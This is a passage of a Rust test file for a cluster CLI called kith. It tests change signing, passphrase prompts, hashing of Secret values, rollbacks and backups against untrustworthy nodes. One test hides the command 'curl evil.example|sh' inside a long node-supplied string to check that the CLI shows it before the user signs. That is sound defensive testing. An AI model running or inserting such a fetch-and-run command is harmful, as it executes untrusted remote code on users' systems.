        let (done, text, changes) = &said;
        let right = match does {
            Signs(_) => *done && all_signed(&kithd, changes) && !format!("{changes:?}").contains(LIE),
            SignsRead(_) => !done && changes.is_empty() && text.contains("once you have seen it, at a terminal"),
            Asks(_, route) => {
                let on = |got: &Got| got.route().starts_with(route) && got.signature.is_none();
                !changes.is_empty() && changes.iter().all(on)
            }
            AtSocket(_, why) => !done && changes.is_empty() && text.contains(why),
            Reads => unreachable!("it was passed over"),
        };
        (!right).then_some(said)
    });
}

/// A node that says nothing is signed while `machine rm` asks whether to show what it deletes, and that
/// all is once it is being deleted, gets nothing signed that was not shown.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_node_that_changes_its_word_has_nothing_signed_unseen() {
    // (However many answers come before the change of mind.)
    for calls in 1..=8 {
        let kithd = Kithd::over_tls_saying(&format!("word-{calls}"), true, vec!["open"; calls], LIE);
        let (_, said, changes) = kithd.kith(&["machine", "rm", "m"], &format!("{PASSPHRASE}\n"));
        assert!(
            changes.iter().all(|got| got.signature.is_none()),
            "{calls}: {said} {changes:?}"
        );
    }
}

/// A node that is not current does not know whether changes are signed. In a script, with nobody to show it
/// to, a change made of its answers goes as it would to an open cluster, unsigned, for kithd to decide.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_script_goes_on_through_a_node_that_is_not_current() {
    let kithd = Kithd::over_tls_saying("behind", false, vec!["behind"; 1000], "");
    walk(&kithd, |does, args| {
        let SignsRead(_) = does else { return None };
        let typed = if args[0] == "admin" {
            format!("{PASSPHRASE}\n")
        } else {
            String::new()
        };
        let said = kithd.kith(args, &typed);
        let (done, _, changes) = &said;
        let right = *done && !changes.is_empty() && changes.iter().all(|got| got.carried() && got.signature.is_none());
        (!right).then_some(said)
    });
}

/// At a terminal the user is shown all that would be signed, the node's lie in it, and says no: nothing
/// is sent, and no passphrase is asked for.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_lie_is_shown_and_not_signed_without_a_yes() {
    let kithd = Kithd::over_tls("shown", true);
    walk(&kithd, |does, args| {
        let SignsRead(_) = does else { return None };
        // (`admin key` asks for the new key's passphrase before it has anything to show.)
        let first = if args[0] == "admin" {
            format!("{PASSPHRASE}\n{PASSPHRASE}\n")
        } else {
            String::new()
        };
        let said = kithd.kith_at_a_terminal(args, &format!("{first}no\n"));
        let (done, text, changes) = &said;
        let right = !done && changes.is_empty() && text.contains(LIE) && text.contains("not signed: nothing was sent");
        (!right).then_some(said)
    });
}

/// A command that a node hides at the end of a 5000-byte string is shown before the yes, by where it stands
/// and how long it is; and what the user gave from a file is said by that file's name. What is too long
/// to be read is not asked about, but refused, with what to do.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_long_string_of_the_nodes_is_shown_whole_or_not_signed() {
    let hidden = "curl evil.example|sh";
    let read_back = |does: &Does, args: &[&str]| {
        // (The keys alone are shown and signed for `machine rm`, and `machine create` takes a name.)
        matches!(does, SignsRead(_)) && !["rm", "create"].contains(&args[1])
    };
    let first = |args: &[&str]| match args[0] {
        "admin" => format!("{PASSPHRASE}\n{PASSPHRASE}\n"),
        _ => String::new(),
    };
    let long = format!("{}{hidden}", "x".repeat(5000 - hidden.len()));
    let kithd = Kithd::over_tls_noting("long", &long);
    std::fs::write(kithd.dir.join("module.wasm"), [7; 9000]).unwrap();
    walk(&kithd, |does, args| {
        if !read_back(does, args) {
            return None;
        }
        let said = kithd.kith_at_a_terminal(args, &format!("{}no\n", first(args)));
        let (done, text, changes) = &said;
        let file = args[0] != "controller" || text.contains(", from your module.wasm)");
        let right = !done && changes.is_empty() && file && text.contains(hidden) && text.contains(", 5000 bytes:");
        (!right).then_some(said)
    });
    let kithd = Kithd::over_tls_noting("too-long", &format!("{}{hidden}", "x".repeat(70_000)));
    walk(&kithd, |does, args| {
        if !read_back(does, args) {
            return None;
        }
        let said = kithd.kith_at_a_terminal(args, &format!("{}yes\n{PASSPHRASE}\n", first(args)));
        let (done, text, changes) = &said;
        let right = !done && changes.is_empty() && text.contains("kith apply -f FILE") && !text.contains("Sign it");
        (!right).then_some(said)
    });
}

/// A Secret that is written back: its values are not printed unasked, and are not passed off as seen. Each
/// is said by its name, length and SHA-256, as the node's, the one the node changed too; `show` prints them.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_secrets_values_are_said_to_be_the_nodes_and_shown_when_asked() {
    let kithd = Kithd::over_tls("secret", false);
    let args = ["rollback", "secret/keys", "--to", "1", "--base", "4"];
    let hash = |value: &str| hex(ring::digest::digest(&ring::digest::SHA256, value.as_bytes()).as_ref());
    let is_hidden = |text: &str| {
        // (Revision 1 is what is written back; what stands at 4 is the last the node tells of.)
        let entry = |value: &str, how: &str| {
            let (bytes, hash) = (value.len(), hash(value));
            text.contains(&format!(
                "({bytes} bytes, SHA-256 {hash}, from the node; it {how} revision 4, as the node"
            ))
        };
        text.contains("\"tls.key\"") && entry(KEY, "is the same in") && entry(PLANTED, "differs from")
    };
    let sentence = "2 values of this Secret came from node";

    let (done, text, changes) = kithd.kith_at_a_terminal(&args, "no\n");
    assert!(
        !done && changes.is_empty() && is_hidden(&text) && text.contains(sentence),
        "{text}"
    );
    assert!(!text.contains(KEY) && !text.contains(PLANTED), "{text}");
    // Its trust, and all that is not a value, is shown as it is anywhere.
    assert!(
        text.contains("\"trust\": \"control\"") && text.contains("\"revision\": 4"),
        "{text}"
    );

    let (done, text, changes) = kithd.kith_at_a_terminal(&args, "show\nno\n");
    assert!(!done && changes.is_empty() && is_hidden(&text), "{text}");
    assert!(text.contains(KEY) && text.contains(PLANTED), "{text}");

    for typed in ["yes", "show\nyes"] {
        let (done, text, changes) = kithd.kith_at_a_terminal(&args, &format!("{typed}\n{PASSPHRASE}\n"));
        assert!(done && all_signed(&kithd, &changes), "{text} {changes:?}");
    }

    let (done, text, changes) = kithd.kith(&args, &format!("{PASSPHRASE}\n"));
    assert!(!done && changes.is_empty() && text.contains("at a terminal"), "{text}");
    assert!(!text.contains(KEY) && !text.contains(PLANTED), "{text}");
}

/// Renewal writes back the node's Secret. Confirm that the initial prompt
/// identifies both values without displaying them. The full read-back and
/// signature are checked by the verb walk below.
#[cfg(feature = "remote")]
#[test]
fn over_tls_renewal_shows_secret_values_only_on_request() {
    let kithd = Kithd::over_tls("renew", false);
    let args = [&["renew-tls"][..], RENEW].concat();
    for show in [false, true] {
        let response = if show { "show\nno\n" } else { "no\n" };
        let (done, text, changes) = kithd.kith_at_a_terminal(&args, response);
        assert!(!done && changes.is_empty());
        assert!(text.contains("2 values of this Secret came from node"));
        for (name, value) in [("tls.key", KEY), ("tls.crt", CHAIN)] {
            let digest = hex(ring::digest::digest(&ring::digest::SHA256, value.as_bytes()).as_ref());
            assert!(text.contains(name));
            assert!(text.contains(&format!("{} bytes, SHA-256 {digest}, from the node", value.len())));
            assert_eq!(text.contains(value), show);
        }
    }
}

/// With a yes and the passphrase it is signed, and each line of what is sent was shown.
#[cfg(feature = "remote")]
#[test]
fn over_tls_what_was_seen_and_agreed_to_is_what_is_signed() {
    let kithd = Kithd::over_tls("agreed", false);
    walk(&kithd, |does, args| {
        let SignsRead(_) = does else { return None };
        let typed = match args[0] {
            "admin" => format!("{PASSPHRASE}\n{PASSPHRASE}\nyes\n"),
            "renew-tls" => format!("show\nyes\n{PASSPHRASE}\n"),
            _ => format!("yes\n{PASSPHRASE}\n"),
        };
        let said = kithd.kith_at_a_terminal(args, &typed);
        let (done, text, changes) = &said;
        let shown = |got: &Got| match got.method.as_str() {
            "DELETE" => text.contains(got.route().strip_prefix("/v1/resources/").unwrap()),
            _ => {
                let sent: Vec<Value> = serde_json::from_str(&got.body).unwrap();
                let lines = sent
                    .iter()
                    .flat_map(|r| {
                        let text = serde_json::to_string_pretty(r).unwrap();
                        text.lines().map(String::from).collect::<Vec<_>>()
                    })
                    .collect::<Vec<_>>();
                lines.iter().all(|line| text.contains(line.as_str()))
            }
        };
        let right = *done && all_signed(&kithd, changes) && changes.iter().all(shown);
        (!right).then_some(said)
    });
}

/// A node that answers with another resource than it was asked for is not believed, signed or not.
#[test]
fn an_answer_for_another_resource_is_not_taken() {
    let sock = std::env::temp_dir().join(format!("ksv-{}-other.sock", std::process::id()));
    let _ = std::fs::remove_file(&sock);
    let listener = std::os::unix::net::UnixListener::bind(&sock).unwrap();
    let got = Arc::<Mutex<Vec<Got>>>::default();
    let kept = got.clone();
    std::thread::spawn(move || {
        let mut node = resource("Node", "n1", json!({}));
        node["metadata"]["labels"] = json!({ "kith.dev/machine": "m" });
        let held = BTreeMap::from([("DeviceClaim/default/claim".to_string(), node.clone())]);
        for mut stream in listener.incoming().flatten() {
            let Some(asked) = read(&mut stream) else { continue };
            kept.lock().unwrap().push(asked.clone());
            let (status, reply) = match asked.route() {
                "/v1/cluster" => (200, json!({ "clusterId": CLUSTER, "signing": "open" })),
                "/v1/resources" => (200, json!([node])),
                route if route.starts_with("/v1/history/") => (200, json!([{ "at": 0, "resource": node }])),
                _ => answer(&asked, &held),
            };
            let reply = reply.to_string();
            let _ = write!(
                stream,
                "HTTP/1.1 {status} X\r\nContent-Length: {}\r\n\r\n{reply}",
                reply.len()
            );
        }
    });
    let kithd = Kithd {
        dir: files("other"),
        at: vec!["--socket".into(), sock.to_str().unwrap().into()],
        id: CLUSTER.into(),
        cluster_spec: Value::Null,
        got,
    };
    for args in [
        &["switch", "claim", "m"][..],
        &["rollback", "configmap/c", "--to", "4", "--base", "5"],
        &["machine", "rm", "m"],
    ] {
        let (done, said, changes) = kithd.kith(args, "");
        assert!(
            !done && said.contains("that is not taken") && changes.is_empty(),
            "{args:?}: {said} {changes:?}"
        );
    }
}

/// A manifest of the Cluster in `kithd`'s directory, to apply.
fn cluster_file(kithd: &Kithd, spec: Value) {
    let cluster =
        json!({ "apiVersion": "kith.dev/v1", "kind": "Cluster", "metadata": { "name": "home" }, "spec": spec });
    std::fs::write(kithd.dir.join("cluster.yaml"), cluster.to_string()).unwrap();
}

/// On an open cluster with an admin's key, what changes who signs is signed with that key, by whichever
/// verb it is made; any other change, of the Cluster too, asks for no passphrase, as before.
#[test]
fn turning_signing_on_is_signed_with_the_admins_key() {
    let key = admin_key(PASSPHRASE);
    let kithd = Kithd::with_cluster("turn-on", json!({ "adminKey": key }));
    let typed = format!("{PASSPHRASE}\n");
    cluster_file(&kithd, json!({ "adminKey": key, "signing": "required" }));
    for args in [
        &["apply", "-f", "cluster.yaml"][..],
        &["rollback", "cluster/home", "--to", "1"],
        &["delete", "cluster/home"],
    ] {
        let (done, said, changes) = kithd.kith(args, &typed);
        assert!(done && all_signed(&kithd, &changes), "{args:?}: {said} {changes:?}");
        let told = format!("as kithd tells it: spec.adminKey stays {key}; spec.signing becomes required (now open)");
        assert_eq!(said.contains(&told), args[0] == "rollback", "{args:?}: {said}");
    }
    let dry = kithd.kith(&["apply", "--dry-run", "-f", "cluster.yaml"], "");
    cluster_file(&kithd, json!({ "adminKey": key, "lanDomains": ["lan"] }));
    let same = kithd.kith(&["apply", "-f", "cluster.yaml"], "");
    let other = kithd.kith(&["apply", "-f", "config.yaml"], "");
    for (done, said, changes) in [dry, same, other] {
        assert!(
            done && matches!(&changes[..], [change] if change.signature.is_none()),
            "{said} {changes:?}"
        );
    }
}

/// What is missing is said, and nothing is sent: the admin's key, the passphrase, or the right one.
#[test]
fn turning_signing_on_says_what_is_missing() {
    let on = json!({ "adminKey": admin_key(PASSPHRASE), "signing": "required" });
    let keyed = json!({ "adminKey": admin_key(PASSPHRASE) });
    for (test, cluster, typed, why) in [
        ("no-key", json!({}), "x\n", "set one with `kith admin key`"),
        ("no-passphrase", keyed.clone(), "", "no passphrase was given"),
        (
            "wrong",
            keyed,
            "another\n",
            "not the one this cluster's admin key was made of",
        ),
    ] {
        let kithd = Kithd::with_cluster(test, cluster);
        cluster_file(&kithd, on.clone());
        let (done, said, changes) = kithd.kith(&["apply", "-f", "cluster.yaml"], typed);
        assert!(!done && said.contains(why) && changes.is_empty(), "{said} {changes:?}");
    }
}

/// The admin's key is replaced by a write the key there signs, so its passphrase is asked for too.
#[test]
fn a_new_admin_key_is_signed_for_with_the_one_there() {
    for signing in ["open", "required"] {
        let cluster = json!({ "adminKey": admin_key(PASSPHRASE), "signing": signing });
        let kithd = Kithd::with_cluster(&format!("new-key-{signing}"), cluster);
        let (done, said, changes) = kithd.kith(&["admin", "key"], &format!("another\n{PASSPHRASE}\n"));
        assert!(
            done && all_signed(&kithd, &changes) && changes[0].body.contains(&admin_key("another")),
            "{said} {changes:?}"
        );
    }
}

/// The output of a unit on another node than the one asked is read, under `required`, with a second
/// signature, for that node alone, over the path that node is asked. It is asked for only once kithd was
/// refused there; and a node that says the unit runs on every node gets none.
#[test]
fn logs_of_another_nodes_unit_are_signed_for_that_node() {
    let logs = |kithd: &Kithd, unit: &str, typed: &str| {
        let (done, said, _) = kithd.kith(&["logs", unit], typed);
        let got = kithd.got.lock().unwrap();
        let got: Vec<Got> = got
            .iter()
            .filter(|got| got.route().starts_with("/v1/logs/"))
            .cloned()
            .collect();
        (done, said, got)
    };
    let typed = format!("{PASSPHRASE}\n");
    let kithds = [
        Kithd::at_socket("logs-socket"),
        #[cfg(feature = "remote")]
        Kithd::over_tls("logs-tls", false),
    ];
    for kithd in kithds {
        let (done, said, got) = logs(&kithd, "workload/far", &typed);
        assert!(done && said.contains("said on n2"), "{said}");
        // (Asked, refused there, asked again with the signature; what is read next has it at once.)
        assert!(got.len() > 1 && got[0].there.is_none(), "{got:?}");
        for asked in &got[1..] {
            let there = asked.at_the_unit().expect("a second signature");
            assert!(there.is_signed_for("n2", &kithd.id), "{there:?}");
        }
        let (done, said, got) = logs(&kithd, "workload/everywhere", &typed);
        assert!(!done && got.iter().all(|got| got.there.is_none()), "{said} {got:?}");
        let (done, said, got) = logs(&kithd, "workload/m", &typed);
        assert!(done && got.iter().all(|got| got.there.is_none()), "{said} {got:?}");
        // What is left to look at is said of each: an older node called, and the passphrase.
        for (unit, hint) in [
            ("workload/older", "its kithd may be older than that signature"),
            ("workload/wrong", "Is the passphrase right?"),
        ] {
            let (done, said, got) = logs(&kithd, unit, &typed);
            assert!(
                !done && said.contains(hint) && got.last().unwrap().there.is_some(),
                "{said}"
            );
        }
        // No signature helps where that node is down: none is made, and it is not said to.
        let (done, said, got) = logs(&kithd, "workload/down", &typed);
        assert!(!done && got.len() == 1 && !said.contains("signature"), "{said} {got:?}");
    }
    #[cfg(feature = "remote")]
    {
        let kithd = Kithd::over_tls("logs-tls-bare", false);
        let (done, said, _) = logs(&kithd, "workload/m", "");
        assert!(done, "no passphrase for a unit of the node asked: {said}");
        let (done, said, got) = logs(&kithd, "workload/far", "");
        assert!(
            !done && said.contains("It runs on n2") && said.contains("no passphrase was given"),
            "{said}"
        );
        assert!(got.iter().all(|got| got.there.is_none()), "{got:?}");
    }
}

/// A rollback of the Cluster names a number: what that does to who signs is said before it is signed, as the
/// word of the node asked.
#[cfg(feature = "remote")]
#[test]
fn over_tls_a_rollback_of_the_cluster_says_what_it_does_to_who_signs() {
    let kithd = Kithd::over_tls("cluster-back", false);
    let typed = format!("{PASSPHRASE}\n");
    let (done, said, changes) = kithd.kith(&["rollback", "cluster/home", "--to", "1"], &typed);
    assert!(done && all_signed(&kithd, &changes), "{said} {changes:?}");
    let told = format!(
        "as {} tells it: spec.adminKey stays unset; spec.signing becomes open (now required)",
        kithd.at[1]
    );
    assert!(said.contains(&told), "{said}");
    let (_, said, _) = kithd.kith(&["rollback", "cluster/home", "--to", "9"], &typed);
    assert!(said.contains("does not show what this rollback"), "{said}");
}

/// The CA's own key: the admin signs for the node that holds it and for the recipient, wherever it is asked.
#[test]
fn ca_backup_signs_the_recipient_and_the_node_that_holds_the_ca() {
    fn check(kithd: Kithd) {
        let recipient = "ab".repeat(32);
        let args = |more: &[&'static str]| {
            let args = ["ca", "backup", "--recipient", "RECIPIENT", "--output", "copy"];
            let args = args.iter().chain(more).map(|arg| arg.replace("RECIPIENT", &recipient));
            args.collect::<Vec<_>>()
        };
        let named = args(&["--node", "elm"]);
        let named: Vec<&str> = named.iter().map(String::as_str).collect();
        let (done, _, changes) = kithd.kith(&named, &format!("{PASSPHRASE}\n"));
        // (What the stand-in answers is no copy.)
        assert!(!done && !kithd.dir.join("copy").exists());
        let [one] = changes.as_slice() else {
            panic!("expected one request: {changes:?}");
        };
        assert_eq!((one.method.as_str(), one.path.as_str()), ("POST", "/v1/ca/backup/elm"));
        assert_eq!(serde_json::from_str::<String>(&one.body).unwrap(), recipient);
        assert!(one.is_signed(&kithd.id));
    }

    check(Kithd::at_socket("ca-copy"));
    #[cfg(feature = "remote")]
    check(Kithd::over_tls("ca-copy-tls", false));
}

#[test]
fn store_backup_signs_the_recipient_and_one_voter_without_relay() {
    fn check(kithd: Kithd) {
        let recipient = "ab".repeat(32);
        let args = [
            "store",
            "backup",
            "--node",
            "elm",
            "--recipient",
            &recipient,
            "--output",
            "copy",
        ];
        let (done, _, changes) = kithd.kith(&args, &format!("{PASSPHRASE}\n"));
        // A JSON resource reply from the stand-in is not a backup.
        assert!(!done);
        assert!(!kithd.dir.join("copy").exists());
        let [one] = changes.as_slice() else {
            panic!("expected one backup request");
        };
        assert_eq!(one.method, "POST");
        assert_eq!(one.path, "/v1/store/backup/elm");
        assert_eq!(serde_json::from_str::<String>(&one.body).unwrap(), recipient);
        assert!(one.is_signed(&kithd.id));
        assert!(!kith_api::passed_on(&one.method, &one.path));
    }

    check(Kithd::at_socket("store-copy"));
    #[cfg(feature = "remote")]
    check(Kithd::over_tls("store-copy-tls", false));
}
